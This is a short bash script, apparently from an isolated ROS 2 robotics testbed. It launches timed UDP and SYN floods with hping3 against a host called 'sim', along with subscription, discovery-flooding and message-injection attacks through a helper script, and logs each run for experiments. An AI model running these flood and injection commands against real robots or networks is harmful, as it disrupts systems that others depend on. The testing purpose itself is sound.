#!/bin/bash
# attack.sh <type> <low|mid|high> <seconds> <tag>. Runs only on the isolated testbed network.
source /opt/ros/jazzy/setup.bash
case $2 in low) US=5000; N=20; HZ=0.5; CH=0.5;; mid) US=500; N=50; HZ=2; CH=1;; high) US=100; N=100; HZ=10; CH=3;; esac
date +%s.%N > /data/$4_attack_start.txt
case $1 in
  udpflood) timeout $3 hping3 --udp -p 9161 -i u$US -d 512 sim ;;
  synflood) timeout $3 hping3 -S -p 9161 -i u$US sim ;;
  subflood) timeout $3 python3 /opt/testbed/peers.py subflood $N ;;
  pubinject) timeout $3 python3 /opt/testbed/peers.py pubinject $HZ ;;
  discflood) timeout $3 python3 /opt/testbed/peers.py discflood $CH ;;
esac > /data/$4_attack.log 2>&1
